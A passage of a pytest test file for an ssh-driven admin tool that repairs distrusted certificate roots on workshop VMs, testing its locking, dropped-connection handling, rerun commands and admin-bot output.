        "/usr/bin/python3 -I /tmp/zab-trust-fix.x1/apt_repair.py",  # #957's review, N3
        "/usr/bin/apt-mark hold macaulay2 gfan", "/usr/bin/python3 -I -c x",
        "sleep 30", f"bash -c {trust_fix.LOOK_CMD}", "apt_repairXpy",
    ]  # fmt: skip
    argv = ["grep", "-E", pattern]
    grep = subprocess.run(argv, input="\n".join(lines) + "\n", capture_output=True, text=True)  # noqa: S603
    assert grep.stdout.splitlines() == lines[:9]
    lock = tmp_path / "trust-fix.lock"
    marker = f"zab-look-test-{os.getpid()}"
    procs = f"ps -eo pid,etime,args | grep -E '[{marker[0]}]{marker[1:]}'"
    assert trust_fix.PROCS in trust_fix.LOOK_CMD
    look = trust_fix.LOOK_CMD.replace("sudo flock", "flock").replace(trust_fix.LOCK, str(lock))
    look = look.replace(trust_fix.PROCS, procs)

    def first_line():
        done = subprocess.run(["bash", "-c", look], capture_output=True, text=True, check=True)  # noqa: S603, S607
        return done.stdout.splitlines()

    assert first_line() == ["none running"]
    child = subprocess.Popen(["bash", "-c", f'exec -a "{marker} x" sleep 30'])  # noqa: S603, S607
    try:
        time.sleep(0.2)
        out = first_line()
        assert out[0] == "no repair holds the lock, but these still run:"
        assert any(x.lstrip().startswith(f"{child.pid} ") and f"{marker} x" in x for x in out)
        holder = subprocess.Popen(["flock", str(lock), "sleep", "30"])  # noqa: S603, S607
        try:
            time.sleep(0.2)
            assert first_line()[0] == "a repair is still running here (its lock is held)"
        finally:
            holder.kill()
            holder.wait()
    finally:
        child.kill()
        child.wait()


def test_a_failed_check_doesnt_list_whats_left_twice():
    """Review round 2 on #856, N2: a left file is in its own list, not also among the failures."""
    check = ["x: 2 bundles", "  DISTRUSTED emSign ECC Root CA - G3: /etc/ssl/certs/a.pem"]
    check.append(f"  DISTRUSTED emSign ECC Root CA - G3: {LEFT[0]['file']}")
    got = trust_fix.FixResult("alice", "198.51.100.7", {"ok": False, "check": check, "left": LEFT})
    out = trust_fix.summary(got, SimpleNamespace(known_hosts="kh"))
    assert out[:2] == ["\nalice:", "  DISTRUSTED emSign ECC Root CA - G3: /etc/ssl/certs/a.pem"]
    assert sum(LEFT[0]["file"] in x for x in out) == 1


def test_a_vm_named_by_its_instance_stopped_again_has_its_new_address_read(monkeypatch):
    """#917 (Codex rounds 1 and 2 on #1322): a VM named by its instance that this run stopped
    again has another address at its start, which `!status` doesn't show: the commands that
    look into it say where to read it, status.py's `--json` of that row, beside this script,
    with this run's roster, `known_hosts` and scope."""
    monkeypatch.setattr(sys, "argv", ["/opt/zab-admin/current/workshop/admin/trust_fix.py"])
    host = Host("198.51.100.7", alias="i-0123456789abcdef0")
    got = trust_fix.FixResult("alice", host, {"ok": False}, cut=True)
    args = SimpleNamespace(known_hosts="kh", roster="r.csv", scope_tag=["workshop=w"])
    out = trust_fix.recovery(got, args, power=trust_fix.AGAIN)
    read = [sys.executable, "-E", "-s", "/opt/zab-admin/current/workshop/admin/status.py",
            "--roster", "r.csv", "--known-hosts", "kh", "--only", "alice", "--json",
            "--tag", "workshop=w"]  # fmt: skip
    assert out[1] == "  !start alice" and "in place of 198.51.100.7 below" in out[2]
    assert out[3] == f"  {shlex.join(read)}"


def test_a_connection_lost_after_the_hold_may_still_be_running(tmp_path, monkeypatch, capsys):
    """Codex round 3 on #856: ssh exits 255 when an established connection drops. After the
    hold's connection worked, the run may have begun and still be going: it is cut, with the
    command that looks into it, and never in a rerun beside itself, only its dry run once the
    look reads `none running`. A 255 before anything began (the hold's) stays `not reached`, and
    so does a dry run's, which changes nothing."""
    run = Runner(REPORT, drop={"198.51.100.7"})
    got = trust_fix.fix_vm(ROW, run, apply=True, script="S", known_hosts="kh")
    assert [c[0] for c in run.calls] == [PROBE, trust_fix.REMOTE_CMD + " --apply"]
    assert got.cut and not got.passed(True)  # the hold is left to lapse: it may still run there
    assert got.row()[-1] == (
        "connection lost after the run began, and it may still be running there: Connection to"
        " 198.51.100.7 closed by remote host."
    )
    look = shlex.join(trust_fix.ssh_argv("198.51.100.7", trust_fix.LOOK_CMD, known_hosts="kh"))
    assert trust_fix.recovery(got, SimpleNamespace(known_hosts="kh"))[1] == f"  {look}"
    dry = trust_fix.fix_vm(ROW, Runner(REPORT, drop={"198.51.100.7"}), apply=False, script="S",
                           known_hosts="kh")  # fmt: skip
    assert not dry.cut and dry.row()[-1].startswith("not reached: Connection to 198.51.100.7")

    def killed(argv, *, timeout_s=120.0, env=None, stdin=None):  # the local ssh killed
        return RunResult(-15 if argv[-1].startswith(trust_fix.REMOTE_CMD) else 0, "", "")

    got = trust_fix.fix_vm(ROW, killed, apply=True, script="S", known_hosts="kh")
    assert got.cut and got.row()[-1] == (
        "connection lost after the run began, and it may still be running there: ssh exit -15"
    )
    early = trust_fix.fix_vm(ROW, Runner(REPORT, probe_ok=False), apply=True, script="S",
                             known_hosts="kh")  # fmt: skip
    assert not early.cut and early.row()[-1].startswith("not reached: ssh: connect to host")
    roster = tmp_path / "roster.csv"
    roster.write_text(
        "slug,email,ip\nalice,a@example.org,198.51.100.7\ncarol,c@example.org,198.51.100.9\n"
    )
    blocked = {"uv": "blocked, nothing installed: /etc/ssl/certs still holds a distrusted root"}
    run = Runner({**REPORT, "steps": blocked}, drop={"198.51.100.7"})
    monkeypatch.setattr(trust_fix, "subprocess_runner", run)
    monkeypatch.setattr(sys, "argv", ["/srv/trust_fix.py"])
    monkeypatch.delenv("SUDO_USER", raising=False)
    assert trust_fix.main(["--roster", str(roster), "--apply", "--known-hosts", "kh"]) == 1
    out = capsys.readouterr().out
    base = [sys.executable, "-E", "-s", "/srv/trust_fix.py", "--roster", str(roster)]
    base += ["--known-hosts", "kh"]
    assert (
        "\nMay still be running on alice: not in any rerun here. Run the first command under its"
        " name above until it reads `none running`, then its dry run:\n"
        f"  {shlex.join([*base, '--only', 'alice'])}\n"
    ) in out
    assert out.endswith(f"rerun them:\n  {shlex.join([*base, '--only', 'carol', '--apply'])}\n")
    assert "--only alice --apply" not in out


def test_the_bots_dry_run_shows_a_row_not_reached_and_its_apply_fails_on_it(
    tmp_path, monkeypatch, capsys
):
    """#992: as `!trust-fix` runs it (`--admin-bot`), a dry run with a VM not reached, a stopped
    one, exits 0 with its row saying so, so that the plan shows it as `!rollout`'s shows a
    stopped VM; by hand it still exits 1. The apply fails on that row, and its rerun is the
    bot's command, never a shell line an organizer can't run."""
    roster = tmp_path / "roster.csv"
    roster.write_text(
        "slug,email,ip\nalice,a@example.org,198.51.100.7\ncarol,c@example.org,198.51.100.9\n"
    )
    monkeypatch.setattr(trust_fix, "subprocess_runner", Runner(REPORT, down={"198.51.100.9"}))
    monkeypatch.setattr(sys, "argv", ["/srv/trust_fix.py"])
    base = ["--roster", str(roster), "--known-hosts", "kh"]
    assert trust_fix.main([*base, "--admin-bot"]) == 0
    out = capsys.readouterr().out
    down = "not reached: ssh: connect to host 198.51.100.9 port 22: timed out"
    assert re.search(rf"\ncarol +198\.51\.100\.9 .*{re.escape(down)}\n", out), out
    assert out.endswith("\n1 VM(s) reached (dry run: nothing changed); not done: carol\n"), out
    assert not re.search(r"^done: ", out, re.M)  # the plan's dry run: the table alone
    assert trust_fix.main(base) == 1  # by hand, as before
    assert capsys.readouterr().out.endswith("; not done: carol\n")
    assert trust_fix.main([*base, "--apply"]) == 1
    assert not re.search(r"^done: ", capsys.readouterr().out, re.M)  # by hand: the table
    assert trust_fix.main([*base, "--admin-bot", "--apply"]) == 1
    out = capsys.readouterr().out
    # each VM's line as it ends, before the table (review round 1 on #994, N1)
    ended = {line for line in out.split("\nparticipant ")[0].splitlines() if line}
    assert ended == {
        "done: alice (198.51.100.7): ok (uv: 0.13.2 -> 0.13.7)",
        f"done: carol (198.51.100.9): {down}",
    }, out
    assert re.search(rf"\ncarol +198\.51\.100\.9 .*{re.escape(down)}\n", out), out
    assert "\n1 VM(s) fixed and checked; not done: carol\n" in out
    assert out.endswith("fix any other cause the rows give. Then rerun them:\n  !trust-fix carol\n")


def test_the_bots_run_that_may_still_go_on_is_sent_again_later(tmp_path, monkeypatch, capsys):
    """#992: under the bot, a run that may still be going on its VM is in no rerun either, and
    the line says to send `!trust-fix` for it later, whose plan's row reads that a repair is
    still running there while it lasts; the pips' upgrade, which the bot doesn't take, stays
    the deployer's command."""
    roster = tmp_path / "roster.csv"
    roster.write_text(
        "slug,email,ip\nalice,a@example.org,198.51.100.7\ncarol,c@example.org,198.51.100.9\n"
    )
    blocked = {"uv": "blocked, nothing installed: /etc/ssl/certs still holds a distrusted root"}
    run = Runner({**REPORT, "steps": blocked}, drop={"198.51.100.7"})
    monkeypatch.setattr(trust_fix, "subprocess_runner", run)
    monkeypatch.setattr(sys, "argv", ["/srv/trust_fix.py"])
    monkeypatch.delenv("SUDO_USER", raising=False)
    args = ["--roster", str(roster), "--known-hosts", "kh", "--apply", "--admin-bot"]
    assert trust_fix.main(args) == 1
    out = capsys.readouterr().out
    assert (
        "\nMay still be running on alice: not in any rerun here. Send this some minutes later:"
        " its plan's row reads `a repair is still running here` while that run lasts (one that"
        " never ends: a deployer, README §10):\n  !trust-fix alice\n"
    ) in out
    assert out.endswith("rerun them:\n  !trust-fix carol\n")
    # a deployer's commands, the look among them, run as the bot's user, its key and known_hosts
    me = pwd.getpwuid(os.getuid()).pw_name
    look = trust_fix.ssh_argv("198.51.100.7", trust_fix.LOOK_CMD, known_hosts="kh")
    assert f"\n  {shlex.join(['sudo', '-u', me, *look])}\n" in out
    pips = SimpleNamespace(
        admin_bot=True, upgrade_left_pips=False, roster="r.csv", known_hosts="kh", apply=True
    )
    assert trust_fix.rerun(pips, ["alice"]) == "!trust-fix alice"
    upgrade = trust_fix.rerun(pips, ["alice"], pips=True)
    assert upgrade.startswith(f"sudo -u {me} ") and "--admin-bot" not in upgrade
    assert upgrade.endswith("--only alice --apply --upgrade-left-pips")
    # #917 (Codex on #1322): a run's lookup goes into its reruns, with --start-stopped or not
    by_hand = SimpleNamespace(**{**vars(pips), "admin_bot": False}, region="us-east-2",
                              scope_tag=["workshop=w"], start_stopped=None)  # fmt: skip
    again = trust_fix.rerun(by_hand, ["alice"])
    assert "--region us-east-2 --scope-tag workshop=w --only alice" in again
    assert "--start-stopped" not in again


#: A run's lifetime, in a process of its own: the remote half loaded from its file, its lock
#: taken; then it sleeps (to be killed), raises, or returns.
HOLDER = """
import importlib.util, sys, time
spec = importlib.util.spec_from_file_location("trust_fix_remote", sys.argv[1])
mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mod)
mod.LOCK = sys.argv[2]
assert mod.take_lock() is not None
if sys.argv[4:]:  # and its idle-stop hold, as an --apply's main writes it once it has the lock
    mod.HOLD, mod.HOLDING = sys.argv[4], True
    mod.hold_on()
print("held", flush=True)
if sys.argv[3] == "sleep":
    time.sleep(60)
elif sys.argv[3] == "raise":
    raise RuntimeError("a step that raised past guarded")
"""


def test_one_run_at_a_time_by_the_lock_its_process_holds(tmp_path, monkeypatch, capsys):
    """Codex round 4 on #856: a run holds its lock for as long as its process lives, so a second
    one, an --apply, --upgrade-left-pips or a dry run, refuses at once with `running` and does
    nothing; the lock is gone once the first ends, however: killed, failed or done."""
    mod = trust_fix_remote
    monkeypatch.setattr(mod, "LOCK", str(tmp_path / "trust-fix.lock"))
    monkeypatch.setattr(mod, "HOLD", str(tmp_path / "zab-idle-stop.hold"))
    monkeypatch.setattr(mod, "run_steps", lambda *a: pytest.fail("a refused run did a step"))

    def holder(mode):
        argv = [sys.executable, "-I", "-c", HOLDER, str(trust_fix.REMOTE), mod.LOCK, mode]
        proc = subprocess.Popen(argv, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)  # noqa: S603
        assert proc.stdout.readline() == "held\n"
        return proc

    def free():
        fd = mod.take_lock()
        if fd is not None:
            os.close(fd)
        return fd is not None

    first = holder("sleep")
    for argv in (["--apply"], ["--apply", "--upgrade-left-pips"], []):
        assert mod.main(argv) == 0
        report = json.loads(capsys.readouterr().out.splitlines()[-1])
        assert report["running"] is True and report["steps"] == {} and not report["ok"]
    first.send_signal(signal.SIGKILL)  # a kill of the remote process
    first.wait(timeout=10)
    assert free()
    for mode, code in (("raise", 1), ("return", 0)):  # a failure, a normal end
        proc = holder(mode)
        assert proc.wait(timeout=10) == code
        assert free()
    assert (tmp_path / "trust-fix.lock").stat().st_mode & 0o777 == 0o600


def test_a_run_refused_by_the_lock_is_still_running_and_never_rerun(tmp_path, monkeypatch, capsys):
    """Codex round 4 on #856: the driver reports a refused run as still running, leaves its
    idle-stop hold to the run that holds the lock, and gives it the look, never a rerun."""
    run = Runner({"apply": True, "running": True, "steps": {}, "check": [], "ok": False})
    got = trust_fix.fix_vm(ROW, run, apply=True, script="S", known_hosts="kh")
    assert [c[0] for c in run.calls] == [PROBE, trust_fix.REMOTE_CMD + " --apply"]
    assert got.cut and not got.passed(True)
    assert got.row()[-1] == "a repair is still running here (its lock is held): nothing done"
    assert "flock -n /run/zab-trust-fix.lock true" in trust_fix.LOOK_CMD
    assert trust_fix.LOCK == trust_fix_remote.LOCK
    roster = tmp_path / "roster.csv"
    roster.write_text("slug,email,ip\nalice,a@example.org,198.51.100.7\n")
    monkeypatch.setattr(trust_fix, "subprocess_runner", run)
    monkeypatch.delenv("SUDO_USER", raising=False)
    assert trust_fix.main(["--roster", str(roster), "--apply", "--known-hosts", "kh"]) == 1
    out = capsys.readouterr().out
    assert "\nMay still be running on alice: not in any rerun here." in out
    assert "Not done on" not in out


def test_the_hold_lives_inside_the_lock(tmp_path, monkeypatch, capsys):
    """Codex round 5 on #856: an --apply's idle-stop hold is written once its lock is taken,
    renewed before each step, and removed before the lock goes, by the remote process; a dry
    run writes none."""
    mod = trust_fix_remote
    hold = tmp_path / "zab-idle-stop.hold"
    monkeypatch.setattr(mod, "LOCK", str(tmp_path / "trust-fix.lock"))
    monkeypatch.setattr(mod, "HOLD", str(hold))
    seen = []

    def repair(argv, apply):
        other = mod.take_lock()  # another run's try, while this one works
        seen.append((hold.exists(), other is None, hold.read_text() if hold.exists() else ""))
        return {"apply": apply, "steps": {}, "check": [], "left": [], "ok": True, "uv_ok": True}

    monkeypatch.setattr(mod, "repair", repair)
    assert mod.main(["--apply"]) == 0 and mod.main([]) == 0
    capsys.readouterr()
    (held, locked, expiry), (dry_held, _, _) = seen
    assert held and locked and int(expiry) >= time.time() + mod.HOLD_S - 60
    assert not dry_held  # a dry run changes nothing, the hold included
    assert not hold.exists() and not mod.HOLDING  # removed before the lock went
    monkeypatch.setattr(mod, "HOLDING", True)  # renewed before each step
    hold.write_text("1\n")
    assert mod.guarded(lambda: "done") == "done"
    assert int(hold.read_text()) >= time.time() + mod.HOLD_S - 60


def test_a_run_that_ended_never_removes_the_next_ones_hold(tmp_path, monkeypatch, capsys):
    """Codex round 5 on #856, the order it gave: A ends and lets its lock go; B takes the lock
    and writes its hold; then nothing of A's can remove B's hold: A's driver sends no clean-up
    (its only connections are the probe and the run), and A's remote half removed its own hold
    before its lock went. A late run meanwhile is refused and leaves B's hold as it was."""
    mod = trust_fix_remote
    hold = tmp_path / "zab-idle-stop.hold"
    monkeypatch.setattr(mod, "LOCK", str(tmp_path / "trust-fix.lock"))
    monkeypatch.setattr(mod, "HOLD", str(hold))
    done = {"apply": True, "steps": {}, "check": [], "left": [], "ok": True, "uv_ok": True}
    monkeypatch.setattr(mod, "repair", lambda argv, apply: done)
    assert mod.main(["--apply"]) == 0  # 1. A, to its end
    capsys.readouterr()
    assert not hold.exists()
    argv = [sys.executable, "-I", "-c", HOLDER, str(trust_fix.REMOTE), mod.LOCK, "sleep", str(hold)]
    b = subprocess.Popen(argv, stdout=subprocess.PIPE, text=True)  # noqa: S603 - 2. B
    try:
        assert b.stdout.readline() == "held\n"
        b_hold = hold.read_text()
        run = Runner(REPORT)  # 3. A's driver: what it sends, all of it
        trust_fix.fix_vm(ROW, run, apply=True, script="S", known_hosts="kh")
        assert [c[0] for c in run.calls] == [PROBE, trust_fix.REMOTE_CMD + " --apply"]
        assert not [c for c in run.calls if "zab-idle-stop.hold" in c[0]]
        assert mod.main(["--apply"]) == 0  # a late run on the VM: refused, B's hold untouched
        assert json.loads(capsys.readouterr().out)["running"] is True
        assert hold.read_text() == b_hold
    finally:
        b.kill()
        b.wait()
    assert hold.read_text() == b_hold  # 4. B killed: its hold lapses at its expiry, as before
